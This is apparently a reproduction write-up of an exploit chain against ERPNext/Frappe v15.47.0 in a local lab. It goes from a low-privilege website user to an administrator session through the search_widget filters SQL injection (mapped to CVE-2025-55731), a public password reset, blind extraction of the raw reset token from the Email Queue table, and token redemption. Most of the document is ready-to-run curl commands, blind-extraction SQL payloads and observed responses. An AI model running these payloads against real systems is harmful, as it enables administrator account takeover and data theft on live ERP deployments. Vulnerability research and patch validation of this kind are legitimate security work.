# First Half Reproduction: Low-Priv User to Admin Takeover

This note documents the validated first half of the chain on a local ERPNext/Frappe `v15.47.0` lab. The outcome is an authenticated session as `admin@local.host` starting from any non-Guest low-privileged account.

The authenticated SQL injection used in this phase most closely matches `CVE-2025-55731` (`GHSA-5p8f-568f-vfq2`), which affects Frappe versions before `15.74.2`.

The chain is:

1. Log in as any valid low-privileged user.
2. Reach `frappe.desk.search.search_widget`.
3. Use raw list `filters` as a boolean SQL injection primitive.
4. Trigger a public password reset for `admin@local.host`.
5. Extract the raw reset token from `tabEmail Queue.message`.
6. Redeem the token through public `update_password()`.
7. Confirm the resulting `admin@local.host` session.

This document stops at admin takeover. The post-admin path to code execution is covered in [`second-half-chain-repro.md`](./second-half-chain-repro.md).

## Validated Environment

The reproduction notes below were validated against:

- Frappe `v15.47.0`
- Base URL `http://127.0.0.1:8000`
- A low-privileged `Website User` session
- Local target account `admin@local.host`

During validation the following lab accounts existed:

- `portal@example.com / Portal123!`
- `admin@local.host / ResetChain123!` after token redemption

Those credentials are local-lab details, not assumptions required by the vulnerability chain itself.

## Relevant Code Paths

The first half depends on three behaviors:

### 1. SQLi entry and sink

- `frappe/frappe/desk/search.py`
  - `search_link()`
  - `search_widget()`
- `frappe/frappe/model/db_query.py`
  - `build_filter_conditions()`

The important behavior is:

- `search_widget()` calls `json.loads(filters)` when `filters` is a string.
- Dict-style filters are normalized into safe tuples.
- List-style string filters survive unchanged.
- `DBQuery.build_filter_conditions()` appends raw string filters directly into SQL conditions.

This is the behavior mapped here to `CVE-2025-55731`.

The sink is effectively:

```python
if isinstance(f, str):
    conditions.append(f)
```

### 2. Public password reset and redemption

- `frappe/frappe/core/doctype/user/user.py`
  - `reset_password(user)`
  - `User.reset_password(send_email=True)`
  - `update_password(new_password, key=...)`

### 3. Email storage

- `frappe/frappe/email/doctype/email_queue/email_queue.py`
  - `EmailQueue`
  - `message`

The queued email stores the reset link containing the raw password reset token.

## Attack Model

The important boundary condition is that this is not a Guest-only chain on this lab. The required starting point is any authenticated non-Guest account, and a plain `Website User` is enough.

The most stable oracle during validation used:

- `doctype=DocType`
- `txt=Us`

That combination gave a non-empty baseline result set and avoided ordinary doctype permission checks.

## Step 1: Obtain a Non-Guest Session

Any valid authenticated account is sufficient. Desk access is not required.

For local validation, a minimal website user was created and then used to log in:

```bash
curl -i -s -b /tmp/erp.cookies \
  -X POST 'http://127.0.0.1:8000/api/method/frappe.client.insert' \
  --data-urlencode 'doc={"doctype":"User","email":"portal@example.com","first_name":"Portal","user_type":"Website User","send_welcome_email":0,"new_password":"Portal123!"}'
```

```bash
curl -s -c /tmp/portal.cookies \
  -X POST 'http://127.0.0.1:8000/api/method/login' \
  --data-urlencode 'usr=portal@example.com' \
  --data-urlencode 'pwd=Portal123!'
```

Expected response:

```json
{"message":"No App","home_page":"/me","full_name":"Portal"}
```

Confirm the session identity:

```bash
curl -i -s -b /tmp/portal.cookies \
  'http://127.0.0.1:8000/api/method/frappe.auth.get_logged_user'
```

Expected response:

```json
{"message":"portal@example.com"}
```

## Step 2: Confirm `search_widget` Is Reachable

With a website-user session, call:

```bash
curl -i -s -b /tmp/portal.cookies \
  'http://127.0.0.1:8000/api/method/frappe.desk.search.search_widget?doctype=DocType&txt=Us&page_length=5'
```

Expected result:

- HTTP `200`
- A non-empty result list
- Session still bound to `portal@example.com`

Example response body:

```json
{"message":[["User","Core"],["User Document Type","Core"],["User Email","Core"], ... ]}
```

Why this matters:

- `@frappe.whitelist()` allows access to authenticated non-Guest users.
- A plain website session is not treated as `Guest`.
- `search_widget` is therefore reachable from low privilege.

## Step 3: Prove the Raw List `filters` SQLi

### Baseline

```bash
curl -s -b /tmp/portal.cookies \
  'http://127.0.0.1:8000/api/method/frappe.desk.search.search_widget?doctype=DocType&txt=Us&page_length=5'
```

This should return normal `DocType` search results.

### False predicate

```bash
curl -s -b /tmp/portal.cookies --get \
  'http://127.0.0.1:8000/api/method/frappe.desk.search.search_widget' \
  --data-urlencode 'doctype=DocType' \
  --data-urlencode 'txt=Us' \
  --data-urlencode 'page_length=5' \
  --data-urlencode 'filters=["1=0"]'
```

Observed response:

```json
{"message":[]}
```

### True predicate

```bash
curl -s -b /tmp/portal.cookies --get \
  'http://127.0.0.1:8000/api/method/frappe.desk.search.search_widget' \
  --data-urlencode 'doctype=DocType' \
  --data-urlencode 'txt=Us' \
  --data-urlencode 'page_length=5' \
  --data-urlencode 'filters=["1=1"]'
```

Observed response:

- Same non-empty result class as the baseline

### Why this proves the sink

The only difference between `filters=["1=0"]` and `filters=["1=1"]` is attacker-controlled SQL. No tuple validation occurs for raw string elements inside a list. That makes the response length a usable boolean oracle.

## Step 4: Why `doctype=DocType` Matters

`search_widget()` contains a branch equivalent to:

```python
ignore_permissions = doctype == "DocType" or (
    cint(ignore_user_permissions)
    and has_permission(...)
)
```

Using `doctype=DocType` suppresses ordinary doctype permission enforcement and makes the oracle usable from very low privilege. That is why the validation examples use:

- `doctype=DocType`
- `txt=Us`

## Step 5: Trigger a Public Reset for `admin@local.host`

The local site administrator was `admin@local.host`, not the literal username `Administrator`. That matters because `reset_password(user)` blocks only the exact name `Administrator`.

Relevant behavior:

```python
if user.name == "Administrator":
    return "not allowed"
```

Trigger the reset as Guest:

```bash
curl -i -s \
  -X POST 'http://127.0.0.1:8000/api/method/frappe.core.doctype.user.user.reset_password' \
  --data-urlencode 'user=admin@local.host'
```

Observed response:

```json
{"_server_messages":"[\"{\\\"message\\\": \\\"Password reset instructions have been sent to your email\\\", \\\"title\\\": \\\"Password Email Sent\\\"}\"]"}
```

This endpoint is public and does not require authentication.

## Step 6: Extract the Raw Reset Token

Triggering the reset causes Frappe to:

1. Generate a random 56-character token.
2. Store a hash of that token in `tabUser.reset_password_key`.
3. Send the raw token in a reset link by email.
4. Store the email body in `tabEmail Queue.message`.

The practical implication is:

- Reading `tabUser.reset_password_key` is not enough because it is hashed.
- Reading `tabEmail Queue.message` is enough because it contains the raw token.

### Boolean oracle shape

The attacker-visible oracle is:

- Non-empty result set => predicate is true
- Empty result set => predicate is false

Generic payload shape:

```text
filters=["1=1 AND (<boolean subquery>)"]
```

Example:

```text
filters=["1=1 AND ascii(substr((select message from `tabEmail Queue` order by creation desc limit 1),{pos},1))>{mid}"]
```

That is sufficient for a blind extractor.

### Quoted-printable detail

The queued reset email is quoted-printable encoded. During validation the reset link appeared in this form:

```text
[Reset your
password](http://127.0.0.1/update-password?key=3D7f776e5753b293536a124b7006=
3bc65fe91d613ae5849400e43fe422)
```

To recover the raw token:

- `=3D` must be decoded to `=`
- `=\r\n` soft line breaks must be removed

The final token length is 56 characters, matching Frappe's `generate_hash(length=56)` behavior.

### Validation shortcut used while developing the chain

Before the boolean extractor was automated in [`solve.py`](./solve.py), the queued email body was inspected through the already-compromised admin SQL console to confirm the exact token format. That shortcut was only used to validate the chain; the intended attacker path is still the boolean oracle above.

Locate the reset link in the newest queued message:

```bash
curl -s -b /tmp/erp.cookies \
  -X POST 'http://127.0.0.1:8000/api/method/frappe.desk.doctype.system_console.system_console.execute_code' \
  --data-urlencode 'doc={"doctype":"System Console","type":"SQL","console":"select name, locate(\"update-password\", message) as pos, locate(\"key=\", message) as keypos from `tabEmail Queue` order by creation desc limit 1","commit":0}'
```

Extract the nearby message fragment:

```bash
curl -s -b /tmp/erp.cookies \
  -X POST 'http://127.0.0.1:8000/api/method/frappe.desk.doctype.system_console.system_console.execute_code' \
  --data-urlencode 'doc={"doctype":"System Console","type":"SQL","console":"select substr(message, greatest(locate(\"update-password\", message)-40,1), 260) as snippet from `tabEmail Queue` order by creation desc limit 1","commit":0}'
```

Convenience SQL expression used to decode the raw key:

```bash
curl -s -b /tmp/erp.cookies \
  -X POST 'http://127.0.0.1:8000/api/method/frappe.desk.doctype.system_console.system_console.execute_code' \
  --data-urlencode 'doc={"doctype":"System Console","type":"SQL","console":"select substring_index(substring_index(replace(replace(message, \"=3D\", \"=\"), \"=\\r\\n\", \"\"), \"key=\", -1), \"\\\"\", 1) as keypart from `tabEmail Queue` order by creation desc limit 1","commit":0}'
```

## Step 7: Redeem the Reset Token

Use the public password update endpoint:

```bash
curl -i -s -c /tmp/resetadmin.cookies \
  -X POST 'http://127.0.0.1:8000/api/method/frappe.core.doctype.user.user.update_password' \
  --data-urlencode 'new_password=ResetChain123!' \
  --data-urlencode 'key=7f776e5753b293536a124b70063bc65fe91d613ae5849400e43fe422'
```

Observed response:

```json
{"message":"/app/home","home_page":"/app/home","full_name":"Administrator"}
```

On success, this endpoint also logs the caller in as the reset user.

## Step 8: Confirm Admin Login

```bash
curl -i -s -b /tmp/resetadmin.cookies \
  'http://127.0.0.1:8000/api/method/frappe.auth.get_logged_user'
```

Expected response:

```json
{"message":"admin@local.host"}
```

At that point the first half is complete: low privilege has become admin.

## Confirmed Conclusions

- `search_widget` is the working entry point.
- `search_link` is just a wrapper around it.
- The vulnerable parameter shape is list-style raw string `filters`.
- The primitive is reachable from a plain website user.
- `doctype=DocType` is the easiest stable oracle because it bypasses ordinary doctype permission checks.
- Public reset for `admin@local.host` works because only the literal `Administrator` account is blocked.
- Queued reset emails expose the raw token needed for takeover.
- The first half is repeatable and is now automated in [`solve.py`](./solve.py).

## Minimal Reproduction Checklist

If you only want the shortest path for the first half:

1. Get any valid website-user session.
2. Confirm `search_widget` works for that session.
3. Confirm `filters=["1=0"]` and `filters=["1=1"]` change the result set.
4. Trigger `reset_password` for `admin@local.host`.
5. Extract the newest token from `tabEmail Queue.message`.
6. Decode quoted-printable and recover the raw key.
7. Call `update_password`.
8. Verify the `admin@local.host` session.
